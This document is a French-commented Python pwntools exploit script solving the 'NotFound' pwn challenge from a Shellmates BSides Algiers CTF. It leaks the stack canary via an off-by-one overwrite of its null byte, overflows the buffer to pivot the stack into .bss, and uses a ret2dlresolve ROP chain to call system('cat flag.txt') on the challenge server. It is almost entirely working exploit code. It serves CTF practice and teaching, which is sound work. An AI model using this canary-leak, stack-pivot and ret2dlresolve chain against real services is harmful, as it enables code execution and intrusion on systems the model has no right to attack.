#!/usr/bin/env python3
"""
NotFound (pwn, id 58) — Shellmates BSides Algiers 2k26

Aucune libc fournie : on utilise ret2dlresolve.
Etapes :
 1) read(0, buf, 41) dans buf[40] : l'octet 41 ecrase le 0x00 de poids faible
    du canary. printf("Hello, %s", buf) depasse alors le canary et le fuit
    (canary bytes 1..7). On retente si un octet nul/nouvelle ligne tronque le leak.
 2) Le 2e read(0, buf, 0x200) permet d'ecraser canary + saved rbp + ret.
    On restaure le canary, on met rbp = BSS+0x30 et on saute au milieu de vuln
    (0x401308) qui fait read(0, rbp-0x30, 0x200) : cela lit notre 2e etage
    directement dans la BSS (adresse fixe car binaire non-PIE).
 3) En fin de fonction, le canary BSS est verifie, puis leave;ret pivote la
    pile dans la BSS. On y a place une chaine ROP ret2dlresolve qui resout
    system et appelle system("cat flag.txt") — aucune libc requise.
"""
from pwn import *
import sys, os, time, re

context.log_level = 'info'
context.binary =ELF(os.path.join(os.path.dirname(os.path.abspath(__file__)), 'chall'))
elf = context.binary

HOST = "pwn-notfound.challenges.bsides.shellmates.club"
PORT = 11407

BSS = 0x404800          # page .bss libre (binaire non-PIE)
FAKE = BSS + 0x100      # emplacement des fausses structures ELF ret2dlresolve
POP_RDI = 0x4011d1      # pop rdi ; ret (fourni par la fonction gadgets())
PLT0 = 0x401020
REENTER_READ = 0x401308 # milieu de vuln: read(0, rbp-0x30, 0x200)

def attempt(local=False):
    p = process('./chall', cwd='.') if local else remote(HOST, PORT)

    # --- Etape 1 : leak du canary via l'off-by-one sur son octet nul ---
    p.recvuntil(b"Name: ")
    p.send(b"A" * 40 + b"B")       # 41 octets : 'B' ecrase le LSB 0x00 du canary
    p.recvuntil(b"Hello, ")
    leak = p.recvuntil(b"\n")[:-1]
    # leak attendu: 40 'A' + 'B' + 7 octets de canary + saved rbp...
    if len(leak) < 48:
        log.warning("Leak trop court/octet nul dans le canary, on retente")
        p.close()
        return None
    canary = b"\x00" + leak[41:48]
    log.success("Canary: " + hex(u64(canary)))

    # --- Etape 2 : 1er overflow -> pivot rbp vers BSS et retour dans vuln ---
    stage1 = b"A" * 40 + canary + p64(BSS + 0x30) + p64(REENTER_READ)
    p.send(stage1)

    # --- Etape 3 : 2e etage lu dans la BSS + chaine ROP ret2dlresolve ---
    dl = Ret2dlresolvePayload(elf, symbol="system", args=["cat flag.txt"], data_addr=FAKE)
    cmd_addr = dl.real_args[0]
    chain = [POP_RDI, cmd_addr, PLT0, dl.reloc_index, 0]
    stage2 = b"J" * 40 + canary + p64(0) + flat(chain)
    stage2 = stage2.ljust(FAKE - BSS, b"\x00") + dl.payload
    assert len(stage2) <= 0x200
    p.send(stage2)

    out = p.recvrepeat(3)
    p.close()
    log.info("Sortie: %r", out)
    m = re.search(rb"shellmates\{[^}]+\}", out)
    if m:
        return m.group().decode()
    return None

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    for i in range(10):
        flag = attempt(local)
        if flag:
            print("FLAG:", flag)
            return
    print("Echec apres plusieurs tentatives")
    sys.exit(1)

if __name__ == "__main__":
    main()
